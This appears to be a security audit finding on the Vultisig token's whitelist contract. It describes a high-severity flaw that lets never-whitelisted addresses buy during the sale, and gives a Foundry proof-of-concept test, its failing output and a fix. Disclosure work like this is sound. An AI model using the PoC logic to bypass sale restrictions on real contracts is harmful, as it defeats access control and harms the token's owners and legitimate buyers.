# H-1: Unwhitelisted buyers (index `0`) pass the whitelist check

## Severity

High

## Contract

`hardhat-vultisig/contracts/Whitelist.sol` — `checkWhitelist()` (called from `VultisigWhitelisted._beforeTokenTransfer`)

## Description

`_addWhitelistedAddress()` assigns whitelist indices starting at **1** (`++_whitelistCount`). An address that was never whitelisted keeps the mapping default of `0`.

The buy check only rejects indices **above** the allowed cap:

```solidity
// Whitelist.sol#L216-L218
if (_allowedWhitelistIndex == 0 || _whitelistIndex[to] > _allowedWhitelistIndex) {
    revert NotWhitelisted();
}
```

Once the owner sets `_allowedWhitelistIndex > 0` to open the sale, `_whitelistIndex[to] == 0` for any non-whitelisted address, and `0 > allowedIndex` is **false**. The check does not revert, so the pool can transfer VULT to that address.

## Root Cause

```solidity
// Whitelist.sol#L232-L236
function _addWhitelistedAddress(address whitelisted) private {
    if (_whitelistIndex[whitelisted] == 0) {
        _whitelistIndex[whitelisted] = ++_whitelistCount;
    }
}
```

- Index `0` means "not whitelisted"
- Index `1..n` are assigned in order of whitelisting
- The check treats `0` as allowed because it only tests the upper bound

## Impact

Anyone can buy VULT through the Uniswap V3 pool during the whitelist phase without being whitelisted. The whitelist — the sale's access control — is ineffective for the whole period it is open. The per-address ETH cap still applies (`_maxAddressCap`, default 3 ETH), so an attacker is capped per address but can repeat from arbitrary addresses.

## Proof of Concept

### Test file: `hardhat-vultisig/test/VultisigWhitelist.H1.t.sol`

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {VultisigWhitelisted} from "../contracts/extensions/VultisigWhitelisted.sol";
import {Whitelist} from "../contracts/Whitelist.sol";
import {MockOracleSuccess} from "../contracts/mocks/MockOracleSuccess.sol";

/**
 * H-1: an address with whitelist index 0 (never whitelisted) can buy during the sale.
 *
 * checkWhitelist() gates buys solely on `from == _pool`, so the address configured as the pool
 * reaches the same code path as Uniswap V3. An EOA stands in for the pool here. Only the
 * whitelist gate is under test — the ETH payment happens on Uniswap, outside these contracts.
 */
contract VultisigWhitelistH1Test is Test {
    VultisigWhitelisted token;
    Whitelist whitelist;
    MockOracleSuccess oracle;

    address constant POOL = address(0xB0E1);
    address constant ATTACKER = address(0xBad);

    uint256 constant BUY_AMOUNT = 1e18;

    function setUp() public {
        token = new VultisigWhitelisted();
        whitelist = new Whitelist();
        oracle = new MockOracleSuccess();

        // Fund the stand-in pool with VULT to sell.
        token.transfer(POOL, 100e18);

        whitelist.setVultisig(address(token));
        token.setWhitelistContract(address(whitelist));
        whitelist.setPool(POOL);
        whitelist.setOracle(address(oracle));
        whitelist.setLocked(false);

        // Owner opens the sale to whitelist index 1.
        whitelist.setAllowedWhitelistIndex(1);
    }

    function test_H1_UnwhitelistedBuyerReceivesTokens() public {
        assertEq(whitelist.whitelistIndex(ATTACKER), 0, "attacker must have index 0 (not whitelisted)");
        assertEq(whitelist.allowedWhitelistIndex(), 1, "sale open to whitelist index 1");

        // Simulate the pool selling VULT to the unwhitelisted address.
        vm.prank(POOL);
        token.transfer(ATTACKER, BUY_AMOUNT);

        // An address that was never whitelisted must not receive tokens during the sale.
        assertEq(
            token.balanceOf(ATTACKER),
            0,
            "BUG: unwhitelisted address (index 0) bought VULT during the whitelist sale"
        );
    }
}
```

### Expected test result

The PoC test fails on the balance assertion: the address with index `0` received `1e18` VULT during the sale, when it should have received none.

```
[FAIL: BUG: unwhitelisted address (index 0) bought VULT during the whitelist sale:
  1000000000000000000 != 0] test_H1_UnwhitelistedBuyerReceivesTokens() (gas: 133348)
```

## Recommended Mitigation

```diff
- if (_allowedWhitelistIndex == 0 || _whitelistIndex[to] > _allowedWhitelistIndex) {
+ if (_whitelistIndex[to] == 0 || _whitelistIndex[to] > _allowedWhitelistIndex) {
      revert NotWhitelisted();
  }
```

## How to Run

```bash
cd codebases/2024-06-vultisig/hardhat-vultisig
forge test --match-contract VultisigWhitelistH1Test -vv
```
